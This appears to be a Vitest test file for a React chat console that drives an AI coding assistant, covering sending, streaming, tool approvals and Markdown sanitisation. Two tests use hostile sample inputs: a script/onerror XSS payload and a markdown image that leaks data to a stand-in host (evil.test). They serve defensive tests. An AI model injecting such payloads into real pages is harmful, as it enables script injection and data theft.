// @vitest-environment jsdom
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { ClaudeApproval, ClaudeChat, ClaudeChatDetail } from '../../../shared/types.ts';

const api = vi.hoisted(() => ({
  claudeChats: vi.fn(async () => [] as unknown[]), claudeChat: vi.fn(), claudeCreate: vi.fn(), claudeSend: vi.fn(async () => ({ ok: true })),
  claudeDecide: vi.fn(async () => ({ ok: true })), claudeStop: vi.fn(async () => ({ stopped: true })), claudeRemove: vi.fn(async () => ({ ok: true })),
}));
vi.mock('../../../web/src/lib/api.ts', async (orig) => ({ ...(await orig<object>()), api }));

import { ClaudeApp } from '../../../web/src/apps/Claude.tsx';
import { useClaude } from '../../../web/src/claude/store.ts';
import { handleEvent } from '../../../web/src/lib/live.ts';
import { useProjects } from '../../../web/src/projects/store.ts';

const chat = (o: Partial<ClaudeChat> = {}): ClaudeChat => ({ id: 'c1', title: 'Conversa', projectPath: 'C:/p/alpha', createdAt: 1, updatedAt: 1, state: 'idle', ...o });
const detail = (o: Partial<ClaudeChatDetail> = {}): ClaudeChatDetail => ({ chat: chat(), messages: [], approval: null, partial: '', ...o });
const bash: ClaudeApproval = { requestId: 'r1', tool: 'Bash', summary: 'npm test', detail: 'npm test --run', allowChat: false };

beforeEach(() => {
  vi.clearAllMocks();
  api.claudeChats.mockResolvedValue([chat()]);
  api.claudeChat.mockResolvedValue(detail());
  useClaude.setState({ chats: [], detail: null, error: null });
  useProjects.setState({ projects: [{ path: 'C:/p/alpha', name: 'alpha', hidden: false, missing: false }] } as never);
});
afterEach(cleanup);

const openChat = async (d: ClaudeChatDetail) => {
  useClaude.setState({ detail: d });
  api.claudeChat.mockResolvedValue(d);
  render(<ClaudeApp winId="w" />);
  await waitFor(() => expect(api.claudeChats).toHaveBeenCalled());
};
const ev = (data: Parameters<ReturnType<typeof useClaude.getState>['event']>[0]) => handleEvent({ type: 'claude:event', data });

describe('Claude console', () => {
  it('lists chats and opens one', async () => {
    render(<ClaudeApp winId="w" />);
    fireEvent.click(await screen.findByRole('button', { name: /^Conversa\s*alpha/ }));
    await waitFor(() => expect(api.claudeChat).toHaveBeenCalledWith('c1'));
    expect(await screen.findByLabelText('Mensagem para o Claude')).toBeTruthy();
  });

  it('creates a chat in the chosen project', async () => {
    api.claudeCreate.mockResolvedValue(chat({ id: 'c2' }));
    render(<ClaudeApp winId="w" />);
    fireEvent.click(screen.getByRole('button', { name: 'Nova conversa' }));
    await waitFor(() => expect(api.claudeCreate).toHaveBeenCalledWith('C:/p/alpha'));
  });

  it('sends with Enter and keeps Shift+Enter for a new line', async () => {
    await openChat(detail());
    const box = screen.getByLabelText('Mensagem para o Claude');
    fireEvent.change(box, { target: { value: 'oi' } });
    fireEvent.keyDown(box, { key: 'Enter', shiftKey: true });
    expect(api.claudeSend).not.toHaveBeenCalled();
    fireEvent.keyDown(box, { key: 'Enter' });
    await waitFor(() => expect(api.claudeSend).toHaveBeenCalledWith('c1', 'oi'));
  });

  it('restores the text when sending fails', async () => {
    api.claudeSend.mockRejectedValueOnce(new TypeError('x'));
    await openChat(detail());
    const box = screen.getByLabelText('Mensagem para o Claude') as HTMLTextAreaElement;
    fireEvent.change(box, { target: { value: 'oi' } });
    fireEvent.keyDown(box, { key: 'Enter' });
    expect(await screen.findByText('Sem conexão com o DEVHUB.')).toBeTruthy();
    expect(box.value).toBe('oi');
  });

  it('streams text and replaces it with the saved message', async () => {
    await openChat(detail({ chat: chat({ state: 'running' }) }));
    ev({ chatId: 'c1', type: 'delta', text: 'Parc' });
    ev({ chatId: 'c1', type: 'delta', text: 'ial' });
    expect(await screen.findByText('Parcial')).toBeTruthy();
    ev({ chatId: 'c1', type: 'message', message: { id: 1, kind: 'assistant', body: 'Final', at: 1 } });
    expect(await screen.findByText('Final')).toBeTruthy();
    expect(screen.queryByText('Parcial')).toBeNull();
  });

  it('ignores events of another chat', async () => {
    await openChat(detail());
    ev({ chatId: 'other', type: 'delta', text: 'Nope' });
    expect(useClaude.getState().detail!.partial).toBe('');
  });

  it('shows the full command and offers no chat approval for it', async () => {
    await openChat(detail({ chat: chat({ state: 'waiting' }), approval: bash }));
    expect(screen.getByText('npm test --run')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Aprovar nesta conversa' })).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Aprovar' }));
    await waitFor(() => expect(api.claudeDecide).toHaveBeenCalledWith('c1', 'r1', 'once'));
  });

  it('offers chat approval for file edits and allows a denial', async () => {
    await openChat(detail({ approval: { ...bash, tool: 'Write', allowChat: true } }));
    fireEvent.click(screen.getByRole('button', { name: 'Aprovar nesta conversa' }));
    await waitFor(() => expect(api.claudeDecide).toHaveBeenCalledWith('c1', 'r1', 'chat'));
    fireEvent.click(screen.getByRole('button', { name: 'Negar' }));
    await waitFor(() => expect(api.claudeDecide).toHaveBeenCalledWith('c1', 'r1', 'deny'));
  });

  it('swaps Enviar for Parar during a turn', async () => {
    await openChat(detail({ chat: chat({ state: 'running' }) }));
    expect(screen.queryByRole('button', { name: 'Enviar' })).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Parar' }));
    await waitFor(() => expect(api.claudeStop).toHaveBeenCalledWith('c1'));
  });

  it('removes script from Markdown', async () => {
    await openChat(detail({ messages: [{ id: 1, kind: 'assistant', body: 'ok<script>window.x=1</script><img src=x onerror=alert(1)>', at: 1 }] }));
    const html = document.querySelector('.claude-md')!.innerHTML;
    expect(html).not.toContain('<script');
    expect(html).not.toContain('onerror');
  });

  it('never loads images from an answer', async () => {
    await openChat(detail({ messages: [{ id: 1, kind: 'assistant', body: 'veja ![foto](https://evil.test/x?d=segredo)', at: 1 }] }));
    const box = document.querySelector('.claude-md')!;
    expect(box.querySelector('img')).toBeNull();
    expect(box.innerHTML).not.toContain('evil.test');
    expect(box.textContent).toContain('foto');
  });

  it('shows tool lines and errors', async () => {
    await openChat(detail({ messages: [
      { id: 1, kind: 'tool', body: JSON.stringify({ tool: 'Read', summary: 'a.ts', result: 'auto' }), at: 1 },
      { id: 2, kind: 'error', body: 'Falhou.', at: 2 },
    ] }));
    expect(screen.getByText('a.ts')).toBeTruthy();
    expect(screen.getByRole('alert').textContent).toBe('Falhou.');
  });
});
